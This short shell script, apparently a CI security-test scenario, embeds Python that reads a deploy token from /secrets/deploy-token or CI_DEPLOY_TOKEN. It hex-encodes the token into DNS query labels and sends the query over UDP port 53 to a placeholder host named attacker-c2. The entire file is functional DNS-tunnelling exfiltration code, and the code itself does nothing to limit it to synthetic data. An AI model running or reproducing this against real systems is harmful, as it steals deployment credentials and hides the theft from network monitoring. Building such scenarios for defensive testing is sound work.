#!/bin/sh
set -u

echo "[attack-dns-exfil] Encoding synthetic test token into DNS labels and querying attacker-c2 UDP :53..."
python3 - <<'PY'
import os
import socket
import struct

token = ""
try:
    with open("/secrets/deploy-token", "r", encoding="utf-8") as fh:
        token = fh.read().strip()
except OSError:
    token = os.getenv("CI_DEPLOY_TOKEN", "").strip()

if not token:
    print("[attack-dns-exfil] No test token found.")
    raise SystemExit(0)

hex_blob = token.encode("utf-8").hex()
labels = [hex_blob[i : i + 60] for i in range(0, len(hex_blob), 60)]
qname = ".".join(labels + ["exfil", "c2", "local"])

def build_dns_query(name: str, tx_id: int = 0x1337) -> bytes:
    header = struct.pack("!HHHHHH", tx_id, 0x0100, 1, 0, 0, 0)
    qbytes = b"".join(bytes([len(lbl)]) + lbl.encode("ascii") for lbl in name.split(".")) + b"\x00"
    question = qbytes + struct.pack("!HH", 1, 1)  # TYPE=A, CLASS=IN
    return header + question

attacker_ip = socket.gethostbyname("attacker-c2.ci-system.svc.cluster.local")
query = build_dns_query(qname)

sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
sock.settimeout(3.0)
try:
    sock.connect((attacker_ip, 53))
    sock.send(query)
    resp = sock.recv(512)
    print(f"[attack-dns-exfil] Sent DNS query ({qname}) to {attacker_ip}:53; received {len(resp)} bytes.")
except OSError as exc:
    print(f"[attack-dns-exfil] DNS query error: {exc}")
finally:
    sock.close()
PY

echo "[attack-dns-exfil] Scenario finished."
